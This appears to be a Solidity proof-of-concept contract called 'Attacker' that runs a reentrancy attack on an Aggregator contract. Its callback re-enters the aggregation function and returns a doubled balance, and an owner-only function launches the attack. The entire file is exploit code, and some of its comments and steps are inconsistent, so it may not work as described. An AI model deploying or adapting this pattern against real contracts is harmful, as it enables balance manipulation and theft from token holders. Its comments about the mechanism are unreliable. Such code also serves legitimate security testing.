// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.5;

import "./IERC20.sol";
import "./Aggregator.sol";

contract Attacker {
    Aggregator public aggregator;
    IERC20 public token;
    address public owner;
    bool private attacking;
    uint256 private reentrancyCount;
    
    constructor(address _aggregator, address _token) {
        aggregator = Aggregator(_aggregator);
        token = IERC20(_token);
        owner = msg.sender;
    }
    
    function maliciousReduce(uint256[] memory balances) external returns (uint256) {
        if (!attacking) {
            // First call - initiate attack
            attacking = true;
            reentrancyCount = 0;
            
            // Transfer tokens to manipulate balances during reentrancy
            token.transfer(address(0xdead), token.balanceOf(address(this)));
            
            // Reenter by calling aggregateBalances again
            address[] memory participants = new address[](1);
            participants[0] = address(this);
            aggregator.aggregateBalances(token, participants, this.maliciousReduce);
            
            return 0; // This value won't be used
        } else {
            // Subsequent calls during reentrancy
            reentrancyCount++;
            
            if (reentrancyCount == 1) {
                // At this point the token transfer hasn't completed but balance is updated
                // Return manipulated result
                return balances[0] * 2; // Double our apparent balance
            } else {
                // Clean up
                attacking = false;
                return balances[0];
            }
        }
    }
    
    function executeAttack() external {
        require(msg.sender == owner, "Not owner");
        address[] memory participants = new address[](1);
        participants[0] = address(this);
        aggregator.aggregateBalances(token, participants, this.maliciousReduce);
    }
}
